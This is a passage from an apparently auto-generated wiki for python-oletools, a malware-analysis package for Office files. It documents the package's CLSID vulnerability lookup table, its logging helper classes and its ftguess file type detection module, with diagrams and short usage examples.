3. Control event handlers are not fully analyzed

Potential areas for future development:

1. Adding support for more control types
2. Deeper analysis of event handlers and their code
3. Enhanced integration with malicious macro detection
4. Improved handling of obfuscated forms data

---

# Page: Internal Components

# Internal Components

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [oletools/common/__init__.py](oletools/common/__init__.py)
- [oletools/common/clsid.py](oletools/common/clsid.py)
- [oletools/common/log_helper/__init__.py](oletools/common/log_helper/__init__.py)
- [oletools/common/log_helper/_json_formatter.py](oletools/common/log_helper/_json_formatter.py)
- [oletools/common/log_helper/_logger_adapter.py](oletools/common/log_helper/_logger_adapter.py)
- [oletools/common/log_helper/_root_logger_wrapper.py](oletools/common/log_helper/_root_logger_wrapper.py)
- [oletools/common/log_helper/log_helper.py](oletools/common/log_helper/log_helper.py)
- [tests/common/test_clsid.py](tests/common/test_clsid.py)

</details>



This document provides a comprehensive overview of the core internal components of the python-oletools package. These components form the foundation that the various analysis tools rely on for their functionality. For information about the analysis tools themselves, see [Core Analysis Tools](#2).

## CLSID Database

The CLSID Database is a critical internal component used for identifying potentially malicious objects in Office files. CLSIDs (Class IDs) are unique identifiers for COM objects in Windows, and certain CLSIDs are known to be associated with security vulnerabilities.

### Structure and Implementation

The database is implemented as a Python dictionary called `KNOWN_CLSIDS` in the `oletools/common/clsid.py` file. Each entry maps a CLSID (in UUID format) to a description that includes information about potential security risks.

```mermaid
graph TD
    CLSID_Module["clsid.py Module"]
    KNOWN_CLSIDS["KNOWN_CLSIDS Dictionary"]
    Security_Tools["Security Analysis Tools"]
    
    CLSID_Module --> KNOWN_CLSIDS
    KNOWN_CLSIDS --> Security_Tools
```

Sources:
- [oletools/common/clsid.py:61-203]()
- [tests/common/test_clsid.py:1-12]()

### CLSID Examples

The database contains hundreds of known CLSIDs. Here's a table with a few notable examples:

| CLSID | Description |
|-------|-------------|
| 00000300-0000-0000-C000-000000000046 | StdOleLink (embedded OLE object - Known Related to CVE-2017-0199, CVE-2017-8570, CVE-2017-8759 or CVE-2018-8174) |
| 00021700-0000-0000-C000-000000000046 | Microsoft Equation 2.0 (Known Related to CVE-2017-11882 or CVE-2018-0802) |
| 0002CE02-0000-0000-C000-000000000046 | Microsoft Equation 3.0 (Known Related to CVE-2017-11882 or CVE-2018-0802) |
| D27CDB6E-AE6D-11CF-96B8-444553540000 | Shockwave Flash Object (may trigger many CVEs) |
| F20DA720-C02F-11CE-927B-0800095AE340 | OLE Package Object (may contain and run any file) |

This database is referenced by analysis tools like `oleid` and `oleobj` to identify potentially dangerous objects embedded in Office files.

Sources:
- [oletools/common/clsid.py:61-203]()

## Logging System

The oletools logging system provides a consistent logging mechanism across all tools in the package. It's designed to be flexible and configurable, with support for both plain text and JSON output formats.

### Architecture

The logging system is implemented in the `oletools/common/log_helper/` directory. Its architecture follows an object-oriented approach that extends Python's standard logging module.

```mermaid
classDiagram
    class LogHelper {
        -_all_names: set
        -_use_json: bool
        -_is_enabled: bool
        -_target_stream
        +get_or_create_silent_logger(name, level)
        +enable_logging(use_json, level, log_format, stream)
        +end_logging()
        -_get_except_hook(old_hook)
        -_get_or_create_logger(name, level, handler)
        -_set_logger_level(logger, level)
        -_log_exists(name)
    }
    
    class OletoolsLoggerAdapter {
        -_json_enabled
        -_is_warn_logger: bool
        +print_str(message, **kwargs)
        +log(lvl, msg, *args, **kwargs)
        +process(msg, kwargs)
        +set_json_enabled_function(json_enabled)
        +set_warnings_logger()
        +level()
        +setLevel(new_level)
    }
    
    class JsonFormatter {
        -_is_first_line: bool
        -msg_formatter: Formatter
        +__init__(other_logger_has_first_line)
        +format(record)
    }
    
    class RootLoggerWrapper {
        +is_logging_initialized()
        +set_formatter(fmt)
        +level()
    }
    
    LogHelper --> OletoolsLoggerAdapter : creates
    LogHelper --> JsonFormatter : uses
    LogHelper --> RootLoggerWrapper : uses
    
    OletoolsLoggerAdapter --|> LoggerAdapter
    JsonFormatter --|> Formatter
```

Sources:
- [oletools/common/log_helper/log_helper.py:93-253]()
- [oletools/common/log_helper/_json_formatter.py:5-60]()
- [oletools/common/log_helper/_logger_adapter.py:5-72]()
- [oletools/common/log_helper/_root_logger_wrapper.py:4-24]()

### Key Components

1. **LogHelper** (`log_helper.py`): The main class that creates and manages loggers. It provides methods to create silent loggers (which don't output anything by default) and to enable/disable logging.

2. **OletoolsLoggerAdapter** (`_logger_adapter.py`): An extension of Python's LoggerAdapter that adds support for JSON output and custom functionality.

3. **JsonFormatter** (`_json_formatter.py`): A formatter that outputs log messages as JSON objects, which is useful for programmatic processing of logs.

4. **RootLoggerWrapper** (`_root_logger_wrapper.py`): A utility that provides functions to interact with the root logger.

```mermaid
graph TD
    Tool["Oletools Tool"] --> LogHelper["LogHelper Interface"]
    LogHelper --> GetLogger["get_or_create_silent_logger()"]
    LogHelper --> EnableLog["enable_logging()"]
    LogHelper --> EndLog["end_logging()"]
    
    GetLogger --> Adapter["OletoolsLoggerAdapter"]
    Adapter --> PyLogging["Python Logging"]
    
    EnableLog --> Formatter["JsonFormatter"]
    EnableLog --> RootWrapper["RootLoggerWrapper"]
    
    Formatter --> PyLogging
    RootWrapper --> PyLogging
    
    PyLogging --> Output["Log Output"]
```

Sources:
- [oletools/common/log_helper/log_helper.py:1-253]()
- [oletools/common/log_helper/__init__.py:1-6]()

### Usage Example

Here's how an oletools module would typically use the logging system:

```python
from oletools.common.log_helper import log_helper

# Create a silent logger (doesn't output anything by default)
logger = log_helper.get_or_create_silent_logger("module_name")

def enable_logging():
    """Enable logging in this module; for use by importing scripts"""
    logger.setLevel(log_helper.NOTSET)
    # Also enable logging in imported modules
    imported_oletool_module.enable_logging()

# Use logger throughout your code
logger.info("Processing file")

def main():
    # Configure logging at the beginning of main
    log_helper.enable_logging(level="info")
    
    # Your main code here
    
    # Clean up logging at the end
    log_helper.end_logging()
```

This approach ensures that:
1. Tools are silent when imported by other scripts
2. Logging can be enabled when tools are run directly
3. Log messages can be formatted consistently across all tools
4. JSON output is supported for integration with other tools

Sources:
- [oletools/common/log_helper/log_helper.py:7-24]()

## Integration with Analysis Tools

The internal components provide foundational capabilities used by the various analysis tools. The diagram below shows the relationships between core libraries and analysis tools:

```mermaid
graph TD
    subgraph "Core Internal Components"
        FTGuess["ftguess<br>File Type Detection"]
        OOXML["ooxml<br>OpenXML Parsing"]
        Crypto["crypto<br>Decryption Support"]
        CLSID["common/clsid<br>CLSID Database"]
        LogHelper["log_helper<br>Logging"]
    end
    
    subgraph "Analysis Tools"
        OleVBA["olevba<br>VBA Macro Analysis"]
        OleID["oleid<br>OLE Security Indicators"]
        MRaptor["mraptor<br>Malicious Macro Detection"]
        MsoDDE["msodde<br>DDE Link Analysis"]
        PyXSWF["pyxswf<br>Flash Content Analysis"]
        OleObj["oleobj<br>Embedded Object Extraction"]
        RTFObj["rtfobj<br>RTF Object Analysis"]
    end
    
    FTGuess --> OleVBA
    FTGuess --> OleID
    FTGuess --> RTFObj
    
    OOXML --> OleVBA
    OOXML --> MsoDDE
    
    Crypto --> OleVBA
    Crypto --> MsoDDE
    
    CLSID --> OleID
    CLSID --> OleObj
    
    LogHelper --> OleVBA
    LogHelper --> OleID
    LogHelper --> MRaptor
```

Sources: High-level overview diagram provided in the prompt.

## Other Core Components

In addition to the CLSID database and logging system described above, oletools includes several other important internal components:

### File Type Detection (ftguess)

The ftguess module provides reliable file type detection capabilities, allowing oletools to accurately determine what kind of file is being analyzed (OLE, OpenXML, RTF, etc.) regardless of file extension. This is a critical security feature since malicious files often use incorrect extensions to evade detection.

### OpenXML Parsing (ooxml)

The ooxml module provides functionality for parsing OpenXML files (docx, xlsx, pptx), which are essentially ZIP archives containing XML files. This module enables tools like olevba and msodde to analyze modern Office file formats.

### Decryption Support (crypto)

The crypto module provides support for decrypting encrypted content in Office files, allowing analysis of protected documents that might contain malicious code.

### Utility Components

These are additional utility components that support the functionality of the analysis tools:

| Component | Description |
|-----------|-------------|
| tablestream | Utility for creating formatted text tables |
| xglob | Enhanced file globbing with recursive folder support |
| io_encoding | Helpers to handle Unicode encoding issues |

Sources: High-level overview diagram provided in the prompt.

## Summary

The internal components of oletools form a robust foundation for the various analysis tools. The CLSID database and logging system are well-documented and structured components, while other components like ftguess, ooxml, and crypto provide essential functionality for file analysis. By understanding these internal components, developers can better leverage and extend the oletools package for security analysis of Office documents.

---

# Page: File Type Detection

# File Type Detection

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [LICENSE.md](LICENSE.md)
- [MANIFEST.in](MANIFEST.in)
- [oletools/LICENSE.txt](oletools/LICENSE.txt)
- [oletools/ftguess.py](oletools/ftguess.py)

</details>



## Purpose and Scope

This document details the file type detection mechanism within the python-oletools package. The `ftguess` module is designed to determine file types based on content analysis rather than just file extensions, with particular focus on Microsoft Office, RTF, and ZIP-based file formats. This capability is a foundational component that enables other tools in the suite to apply appropriate analysis techniques based on accurate file type identification.

For information about how the file type detection is used within specific analysis tools, see [Core Analysis Tools](#2).

Sources: [oletools/ftguess.py:1-12]()

## Overview

The `ftguess` module provides both a Python API and a command-line interface for identifying file types. It uses content signatures, container structures, and internal metadata to recognize various file formats, prioritizing accuracy over relying on file extensions.

### Key Features

- Content-based file identification (not dependent on file extensions)
- Detailed classification by:
  - Container format (OLE, OpenXML, RTF, etc.)
  - Application type (Word, Excel, PowerPoint, etc.)
  - Specific file format (DOCX, XLSX, PPTM, etc.)
- Support for legacy and modern Office formats
- Identification of potentially malicious file characteristics

Sources: [oletools/ftguess.py:5-12](), [oletools/ftguess.py:50]()

## Architecture and Components

### File Type Classification Hierarchy

```mermaid
flowchart TD
    subgraph "Classification Levels"
        Container["Container Type\n(CONTAINER class)"]
        App["Application\n(APP class)"]
        FileType["File Type\n(FTYPE class)"]
    end
    
    Container --> App
    App --> FileType
    
    subgraph "Container Examples"
        OLE["OLE/CFB"]
        ZIP["ZIP"]
        RTF["RTF"]
        OpenXML["OpenXML"]
        FlatOPC["FlatOPC"]
        Binary["Binary"]
    end
    
    subgraph "Application Examples"
        Word["MS Word"]
        Excel["MS Excel"]
        PowerPoint["MS PowerPoint"]
        Office["MS Office (generic)"]
        Windows["Windows"]
    end
    
    subgraph "File Type Examples"
        DOCX["Word2007_DOCX"]
        DOCM["Word2007_DOCM"]
        XLS["Excel97"]
        XLSX["Excel2007_XLSX"]
        PPTX["Powerpoint2007_PPTX"]
        Generic["GENERIC_OLE/OPENXML"]
    end
    
    Container -.-> OLE
    Container -.-> ZIP
    Container -.-> RTF
    Container -.-> OpenXML
    Container -.-> FlatOPC
    Container -.-> Binary
    
    App -.-> Word
    App -.-> Excel  
    App -.-> PowerPoint
    App -.-> Office
    App -.-> Windows
    
    FileType -.-> DOCX
    FileType -.-> DOCM
    FileType -.-> XLS
    FileType -.-> XLSX
    FileType -.-> PPTX
    FileType -.-> Generic
```

Sources: [oletools/ftguess.py:149-190](), [oletools/ftguess.py:195-209](), [oletools/ftguess.py:211-225]()

### Class Hierarchy

```mermaid
classDiagram
    class FType_Base {
        +container
        +application
        +filetype
        +name
        +longname
        +extensions
        +content_types
        +PUID
        +may_contain_vba
        +may_contain_xlm
        +may_contain_ole
        +recognize(ftg)
    }
    
    FType_Base <|-- FType_Unknown
    FType_Base <|-- FType_RTF
    FType_Base <|-- FType_Generic_OLE
    FType_Base <|-- FType_Generic_Zip
    FType_Base <|-- FType_OneNote
    FType_Base <|-- FType_PNG
    FType_Base <|-- FType_EXE_PE
    
    FType_Generic_OLE <|-- FType_OLE_CLSID_Base
    FType_Generic_OLE <|-- FType_Excel97
    FType_Generic_OLE <|-- FType_Excel5
    FType_Generic_OLE <|-- FType_MSI
    
    FType_OLE_CLSID_Base <|-- FType_Word97
    FType_OLE_CLSID_Base <|-- FType_Word6
    
    FType_Generic_Zip <|-- FType_Generic_OpenXML
    
    FType_Generic_OpenXML <|-- FType_Word2007_Base
    FType_Generic_OpenXML <|-- FType_Excel2007
    FType_Generic_OpenXML <|-- FType_Powerpoint2007
    FType_Generic_OpenXML <|-- FType_XPS
    
    class FileTypeGuesser {
        +filepath
        +data
        +container
        +application
        +filetype
        +ftype
        +data_bytesio
        +olefile
        +root_clsid
        +root_clsid_name
        +zipfile
        +root_rels
        +main_part_content_type
        +__init__(filepath, data)
        +__str__()
        +close()
        +is_ole()
        +is_openxml()
        +is_word()
        +is_excel()
        +is_powerpoint()
    }
```

Sources: [oletools/ftguess.py:268-288](), [oletools/ftguess.py:790-908]()

## Detection Process

The file type detection process follows a hierarchical approach, first identifying the container format, then determining the application type, and finally identifying the specific file type.

### Detection Workflow

```mermaid
flowchart TD
    Input["Input File/Data"] --> Create["Create FileTypeGuesser\ninstance"]
    Create --> DetectContainer["Detect Container Type"]
    
    DetectContainer --> IsRTF{"Is RTF?"}
    DetectContainer --> IsOLE{"Is OLE?"}
    DetectContainer --> IsZip{"Is ZIP?"}
    DetectContainer --> IsOther{"Other Types\n(OneNote, PE, etc.)"}
    
    IsRTF -->|Yes| RTFType["Classify as RTF"]
    
    IsOLE -->|Yes| CheckCLSID["Check Root Storage CLSID"]
    CheckCLSID --> MapCLSID["Map CLSID to File Type"]
    
    IsZip -->|Yes| CheckOpenXML{"Is OpenXML?"}
    
    CheckOpenXML -->|Yes| ParseRelationships["Parse rels and\nContent Types"]
    ParseRelationships --> FindMainPart["Identify Main Part\nContent Type"]
    FindMainPart --> MapContentType["Map Content Type\nto File Type"]
    
    CheckOpenXML -->|No| GenericZip["Classify as\nGeneric ZIP"]
    
    IsOther -->|Yes| SpecificChecks["Format-specific\nDetection Logic"]
    
    RTFType --> Return["Return File Type Information"]
    MapCLSID --> Return
    GenericZip --> Return
    MapContentType --> Return
    SpecificChecks --> Return
```

Sources: [oletools/ftguess.py:790-858]()

## File Type Recognition Methods

Each file format is detected using specific recognition methods:

### Container Detection

| Container Type | Detection Method |
|----------------|------------------|
| RTF | Checks if file starts with `{\\rt` signature |
| OLE | Uses `olefile.isOleFile()` to verify OLE structure |
| ZIP | Uses `zipfile.is_zipfile()` to verify ZIP structure |
| OpenXML | Checks for `_rels/.rels` file within ZIP container |
| OneNote | Checks for OneNote GUID signature |
| PNG | Checks for PNG signature (`\x89PNG\r\n\x1A\n`) |

Sources: [oletools/ftguess.py:304-307](), [oletools/ftguess.py:318-340](), [oletools/ftguess.py:373-384](), [oletools/ftguess.py:396-444](), [oletools/ftguess.py:702-706](), [oletools/ftguess.py:722-723]()

### OLE File Type Recognition

OLE files are primarily identified by their Root Storage CLSID:

| CLSID | File Type |
|-------|-----------|
| 00020906-0000-0000-C000-000000000046 | Word 97-2003 Document |
| 00020900-0000-0000-C000-000000000046 | Word 6-7 Document |
| 00020820-0000-0000-C000-000000000046 | Excel 97-2003 Workbook |
| 00020810-0000-0000-C000-000000000046 | Excel 5.0/95 Workbook |
| 64818D10-4F9B-11CF-86EA-00AA00B929E8 | PowerPoint 97-2003 Presentation |
| 000C1084-0000-0000-C000-000000000046 | Windows Installer Package (MSI) |

Sources: [oletools/ftguess.py:729-742]()

### OpenXML File Type Recognition

OpenXML files are identified by examining the content type of the main part:

1. Parse `_rels/.rels` to find the main part reference
2. Parse `[Content_Types].xml` to determine the content type of the main part
3. Map the content type to a specific file type

Examples of content type mappings:

| Content Type | File Type |
|--------------|-----------|
| application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml | Word 2007+ Document (.docx) |
| application/vnd.ms-word.document.macroEnabled.main+xml | Word 2007+ Macro-Enabled Document (.docm) |
| application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml | Excel 2007+ Workbook (.xlsx) |
| application/vnd.ms-excel.sheet.macroEnabled.main+xml | Excel 2007+ Macro-Enabled Workbook (.xlsm) |

Sources: [oletools/ftguess.py:396-479](), [oletools/ftguess.py:746-772]()

## Using the File Type Detection API

### Basic Usage

```python
from oletools.ftguess import ftype_guess

# Using a file path
ftg = ftype_guess(filepath='document.docx')

# Using file data
with open('document.docx', 'rb') as f:
    data = f.read()
ftg = ftype_guess(data=data)

# Accessing file type information
print(f"Container: {ftg.container}")
print(f"Application: {ftg.application}")
print(f"File Type: {ftg.filetype}")
print(f"Description: {ftg.ftype.longname}")

# Checking specific file types
if ftg.is_ole():
    print("This is an OLE file")
if ftg.is_word():
    print("This is a Word document")
if ftg.is_excel():
    print("This is an Excel workbook")

# Always close the FileTypeGuesser when done
ftg.close()
```

Sources: [oletools/ftguess.py:790-908](), [oletools/ftguess.py:913-914]()

### Command-Line Usage

The module can also be used as a command-line tool:

```
ftguess [options] <filename> [filename2 ...]
```

Options:
- `-r`: Find files recursively in subdirectories
- `-z PASSWORD`: Open first file from a zip archive, using the provided password
- `-f PATTERN`: Specify file pattern within zip archives (wildcards supported)
- `-l LEVEL`: Set logging level (debug/info/warning/error/critical)

Sources: [oletools/ftguess.py:930-986]()

## Integration with Other Components

The `ftguess` module serves as a foundation for many other tools in the oletools suite, enabling them to identify file types before performing specialized analysis.

```mermaid
flowchart TD
    ftguess["ftguess\nFile Type Detection"] --> olevba["olevba\nVBA Macro Extraction"]
    ftguess --> oleid["oleid\nSecurity Indicators"]
    ftguess --> rtfobj["rtfobj\nRTF Object Analysis"]
    ftguess --> msodde["msodde\nDDE Link Analysis"]
    ftguess --> oleobj["oleobj\nEmbedded Object Analysis"]
    
    subgraph "Detection Process"
        detection["1. Detect File Type"] --> container["2. Identify Container"]
        container --> format["3. Determine Format"]
        format --> analysis["4. Apply Appropriate Analysis"]
    end
    
    ftguess -.-> detection
```

Sources: [oletools/ftguess.py:5-12]()

## File Format Support

The module currently supports detection of the following file formats:

### Document Formats

| Format Category | Specific Formats |
|-----------------|------------------|
| Word | Word 6-7, Word 97-2003 (.doc, .dot), Word 2007+ (.docx, .docm, .dotx, .dotm) |
| Excel | Excel 5.0/95, Excel 97-2003 (.xls, .xlt, .xla), Excel 2007+ (.xlsx, .xlsm, .xlsb, .xltx, .xltm, .xlam) |
| PowerPoint | PowerPoint 97-2003 (.ppt, .pps, .pot), PowerPoint 2007+ (.pptx, .pptm, .ppsx, .ppsm) |
| RTF | Rich Text Format (.rtf) |
| Other Office | OneNote (.one) |

### Other Formats

| Format Category | Specific Formats |
|-----------------|------------------|
| Container | Generic OLE/CFB, Generic ZIP, Generic OpenXML |
| Executable | Windows PE (.exe, .dll, .sys, .scr) |
| Graphics | PNG (.png) |
| Installer | Windows Installer (.msi) |

Sources: [oletools/ftguess.py:149-194](), [oletools/ftguess.py:484-770]()

## Future Development

The module is under active development, with the following areas marked for improvement:

- Support for additional file formats
- More reliable detection for specific Office formats
- Enhanced detection for files without clear signatures

Note: The development status is indicated in the code as "WORK IN PROGRESS," and users are encouraged to check for updates and report issues.

Sources: [oletools/ftguess.py:52-55](), [oletools/ftguess.py:937-938]()

---

# Page: CLSID Database

# CLSID Database

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [oletools/common/__init__.py](oletools/common/__init__.py)
- [oletools/common/clsid.py](oletools/common/clsid.py)
- [tests/common/test_clsid.py](tests/common/test_clsid.py)

</details>



The CLSID Database is a core library component in the python-oletools package that provides a comprehensive collection of known Class Identifiers (CLSIDs) and associated information about potential vulnerabilities. This database serves as a reference for several analysis tools in the package to identify suspicious or malicious objects in OLE and Office documents.

## Overview

Class Identifiers (CLSIDs) are globally unique identifiers (GUIDs) used by the Component Object Model (COM) to identify object classes in Windows systems. In the context of Office documents and OLE files, CLSIDs identify embedded objects, ActiveX controls, and other components that may present security risks.

The CLSID Database in oletools maps these identifiers to human-readable descriptions and includes information about known vulnerabilities associated with specific objects.

Sources: [oletools/common/clsid.py:1-11]()

## Implementation

The CLSID Database is implemented as a Python dictionary named `KNOWN_CLSIDS` in the `oletools.common.clsid` module. Each entry maps a CLSID string (as the key) to a descriptive string (as the value) that includes:

- The object's name or description
- Associated CVE identifiers when applicable
- Potential security implications

All CLSIDs in the database are stored in uppercase format for consistent lookup, which is verified by the test suite.

```mermaid
classDiagram
    class "CLSID Module" {
        +KNOWN_CLSIDS: dict
        +__version__
    }
    
    class "KNOWN_CLSIDS Dictionary" {
        +String CLSID
        +String Description
    }
    
    "CLSID Module" --> "KNOWN_CLSIDS Dictionary" : contains
```

Sources: [oletools/common/clsid.py:61-203](), [tests/common/test_clsid.py:1-12]()

## Key CLSID Categories

The database contains several categories of CLSIDs, including:

1. **Known Vulnerable Objects**: CLSIDs associated with specific CVEs
2. **Office Document Types**: Word, Excel, PowerPoint document classes
3. **Embedded Object Types**: OLE Package Objects, Equation Objects
4. **ActiveX Controls**: Various controls with potential security implications
5. **Monikers**: Special COM objects that can reference external resources
6. **Protocol Handlers**: Objects that handle various URL protocols

### Notable Examples

| CLSID | Description | Security Implication |
|-------|-------------|----------------------|
| 00000300-0000-0000-C000-000000000046 | StdOleLink | Known Related to CVE-2017-0199, CVE-2017-8570, CVE-2017-8759 or CVE-2018-8174 |
| 00020C01-0000-0000-C000-000000000046 | OLE Package Object | May contain and run any file |
| 00021700-0000-0000-C000-000000000046 | Microsoft Equation 2.0 | Known Related to CVE-2017-11882 or CVE-2018-0802 |
| 79EAC9E0-BAF9-11CE-8C82-00AA004BA90B | URL Moniker | May trigger CVE-2017-0199, CVE-2017-8570, or CVE-2018-8174 |
| D27CDB6E-AE6D-11CF-96B8-444553540000 | Shockwave Flash Object | May trigger many CVEs |

Sources: [oletools/common/clsid.py:61-203]()

## Integration in oletools

The CLSID Database is used by several tools within oletools to identify potentially malicious components in analyzed files:

```mermaid
flowchart TD
    subgraph "CLSID Database"
        clsid["common/clsid.py\nKNOWN_CLSIDS"]
    end
    
    subgraph "Analysis Tools"
        oleid["oleid\nOLE Security Indicators"]
        oleobj["oleobj\nEmbedded Object Extraction"]
    end
    
    clsid --> oleid
    clsid --> oleobj
    
    subgraph "Analysis Flow"
        file["Input File"] --> detect["Detect Objects"]
        detect --> lookup["Lookup CLSIDs"]
        lookup --> report["Report Security Risks"]
    end
    
    lookup --> clsid
```

### Usage in oleid

The `oleid` tool uses the CLSID Database to identify suspicious objects within OLE files by looking up the CLSIDs of embedded objects against the database. When a match is found with a known risky CLSID, `oleid` reports it as a potential security indicator.

### Usage in oleobj

The `oleobj` tool uses the database when extracting embedded objects to provide context about the objects it finds, especially highlighting those with known security implications.

Sources: [oletools/common/clsid.py:4-10]()

## Sources and Maintenance

The CLSID Database is compiled from multiple sources, including:

1. Known-bad CLSIDs from Cuckoo Sandbox
2. Security research and CVE analyses
3. Documentation of COM objects
4. Analysis of exploit documents

The database is periodically updated as new vulnerabilities and exploits are discovered. The changelog in the source file indicates when new CLSIDs are added.

Sources: [oletools/common/clsid.py:38-45](), [oletools/common/clsid.py:49-60]()

## CLSID Lookup Process

```mermaid
sequenceDiagram
    participant "Analysis Tool" as Tool
    participant "CLSID Database" as DB
    participant "Report" as Report
    
    Tool->>Tool: Extract CLSID from document
    Tool->>DB: Look up CLSID
    alt CLSID found in database
        DB->>Tool: Return object description and risk information
        Tool->>Report: Add security warning with CVE references
    else CLSID not found
        DB->>Tool: No specific information available
        Tool->>Report: Log unknown CLSID
    end
```

Sources: [oletools/common/clsid.py:61-203]()

---

# Page: Logging System

# Logging System

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [oletools/common/log_helper/__init__.py](oletools/common/log_helper/__init__.py)
- [oletools/common/log_helper/_json_formatter.py](oletools/common/log_helper/_json_formatter.py)
- [oletools/common/log_helper/_logger_adapter.py](oletools/common/log_helper/_logger_adapter.py)
- [oletools/common/log_helper/_root_logger_wrapper.py](oletools/common/log_helper/_root_logger_wrapper.py)
- [oletools/common/log_helper/log_helper.py](oletools/common/log_helper/log_helper.py)
- [tests/common/__init__.py](tests/common/__init__.py)
- [tests/common/log_helper/__init__.py](tests/common/log_helper/__init__.py)
- [tests/common/log_helper/log_helper_test_imported.py](tests/common/log_helper/log_helper_test_imported.py)
- [tests/common/log_helper/log_helper_test_main.py](tests/common/log_helper/log_helper_test_main.py)
- [tests/common/log_helper/test_log_helper.py](tests/common/log_helper/test_log_helper.py)
- [tests/common/log_helper/third_party_importer.py](tests/common/log_helper/third_party_importer.py)

</details>



## Overview and Purpose

The Logging System in oletools provides a standardized way to handle log output across all tools in the package. It ensures silent operation when oletools components are imported by external tools, while allowing detailed logging when tools are run directly. The system supports both text and JSON-formatted output, properly captures warnings, and ensures graceful termination even when exceptions occur.

This document covers the internal logging architecture, helper classes, and usage patterns. For information about integration into specific tools, see the documentation for those tools in the [Core Analysis Tools](#2) section.

Sources: [oletools/common/log_helper/log_helper.py:1-27]()

## Architecture

The oletools logging system extends Python's built-in logging framework with customized behavior to meet the specific needs of security analysis tools. It provides a silent-by-default approach to avoid unwanted output when imported by other tools, while maintaining the ability to enable comprehensive logging when needed.

```mermaid
flowchart TD
    subgraph "External Application" 
        extApp["External Application"]
    end
    
    subgraph "Oletools CLI Tool"
        mainModule["Main Tool Module"]
    end
    
    subgraph "Oletools Logging System"
        logHelper["LogHelper Class"]
        logAdapter["OletoolsLoggerAdapter"]
        jsonFormatter["JsonFormatter"]
        rootWrapper["Root Logger Wrapper"]
    end
    
    subgraph "Python Standard Library"
        stdLogging["logging Module"]
    end
    
    extApp -->|"imports and uses\nsilent loggers"| logHelper
    mainModule -->|"1. enable_logging()\n2. create loggers\n3. log messages\n4. end_logging()"| logHelper
    logHelper -->|"creates and configures"| logAdapter
    logHelper -->|"optionally configures"| jsonFormatter
    logHelper -->|"checks/configures"| rootWrapper
    logAdapter -->|"extends"| stdLogging
    jsonFormatter -->|"extends Formatter"| stdLogging
    rootWrapper -->|"wraps root logger"| stdLogging
```

Sources: [oletools/common/log_helper/log_helper.py:93-253](), [oletools/common/log_helper/_logger_adapter.py:1-72](), [oletools/common/log_helper/_json_formatter.py:1-60](), [oletools/common/log_helper/_root_logger_wrapper.py:1-24]()

## Key Components

The logging system consists of several integrated components:

### LogHelper Class

The core class that manages the creation and configuration of loggers throughout the application. It provides methods to create silent loggers by default and enable/disable logging as needed.

Key methods:
- `get_or_create_silent_logger()`: Creates a logger with high log level and NullHandler
- `enable_logging()`: Initializes the root logger and enables logging for all created loggers
- `end_logging()`: Properly terminates logging (especially important for JSON output)

```mermaid
classDiagram
    class LogHelper {
        -_all_names: set
        -_use_json: bool
        -_is_enabled: bool
        -_target_stream: stream
        +get_or_create_silent_logger(name, level): OletoolsLoggerAdapter
        +enable_logging(use_json, level, log_format, stream, other_logger_has_first_line): void
        +end_logging(): void
        -_get_except_hook(old_hook): function
        -_get_or_create_logger(name, level, handler): OletoolsLoggerAdapter
        -_set_logger_level(logger, level): void
        -_log_exists(name): bool
    }
```

Sources: [oletools/common/log_helper/log_helper.py:93-253]()

### OletoolsLoggerAdapter

A custom adapter that wraps standard Python loggers to provide enhanced functionality:

- Adds a `type` field to log records for categorization
- Provides a `print_str` method that replaces standard `print()` calls for consistent output
- Handles setting log levels and JSON formatting

```mermaid
classDiagram
    class LoggerAdapter {
        <<Python Standard Library>>
        +logger: Logger
        +extra: dict
        +process(msg, kwargs): tuple
        +log(level, msg, *args, **kwargs): void
    }
    
    class OletoolsLoggerAdapter {
        -_json_enabled: function
        -_is_warn_logger: bool
        +print_str(message, **kwargs): void
        +log(lvl, msg, *args, **kwargs): void
        +process(msg, kwargs): tuple
        +set_json_enabled_function(json_enabled): void
        +set_warnings_logger(): void
        +level(): int
        +setLevel(new_level): void
    }
    
    LoggerAdapter <|-- OletoolsLoggerAdapter
```

Sources: [oletools/common/log_helper/_logger_adapter.py:1-72]()

### JsonFormatter

A custom formatter that converts log records to JSON format for machine parsing:

- Handles proper JSON structure with commas between entries
- Adds metadata such as message type and log level
- Ensures valid JSON even when exceptions occur during formatting

Sources: [oletools/common/log_helper/_json_formatter.py:1-60]()

### Root Logger Wrapper

A utility module that provides functions to interact with the root logger:

- Checks if logging is initialized
- Sets formatters for handlers
- Accesses the root logger's level

Sources: [oletools/common/log_helper/_root_logger_wrapper.py:1-24]()

## Usage Patterns

### Standard Usage Pattern

The recommended way to use logging in oletools modules:

```
# At the start of your file:
from oletools.common.log_helper import log_helper

logger = log_helper.get_or_create_silent_logger("module_name")

def enable_logging():
    '''Enable logging in this module; for use by importing scripts'''
    logger.setLevel(log_helper.NOTSET)
    imported_oletool_module.enable_logging()
    other_imported_oletool_module.enable_logging()

# Your code using logger instead of logging...

def main():
    log_helper.enable_logging(level=...)   # instead of logging.basicConfig
    # Your main code...
    log_helper.end_logging()
```

Sources: [oletools/common/log_helper/log_helper.py:1-27](), [tests/common/log_helper/log_helper_test_main.py:1-98]()

### Logging Flow

The diagram below illustrates how logging flows from modules to output:

```mermaid
flowchart TD
    subgraph "Module A"
        loggerA["Silent Logger"]
    end
    
    subgraph "Module B"
        loggerB["Silent Logger"]
    end
    
    subgraph "Main Module"
        mainCode["Main Code"]
        enableLogging["enable_logging()"]
        endLogging["end_logging()"]
    end
    
    subgraph "Logging System"
        rootLogger["Root Logger"]
        handler["Handler(s)"]
        formatter["Formatter"]
    end
    
    mainCode --> enableLogging
    enableLogging -->|"1. Configure"| rootLogger
    enableLogging -->|"2. Set NOTSET level\non all loggers"| loggerA
    enableLogging -->|"2. Set NOTSET level\non all loggers"| loggerB
    
    loggerA -->|"Log messages\n(propagate=True)"| rootLogger
    loggerB -->|"Log messages\n(propagate=True)"| rootLogger
    rootLogger -->|"Forward\nmessages"| handler
    handler -->|"Format\nmessages"| formatter
    formatter -->|"Output"| output((Output))
    
    mainCode --> endLogging
    endLogging -->|"Clean up"| rootLogger
    
    output --> textOutput["Text Output"]
    output --> jsonOutput["JSON Output"]
    
    classDef phase fill:#f9f9f9,stroke:#333,stroke-width:1px;
    class enableLogging,endLogging phase;
```

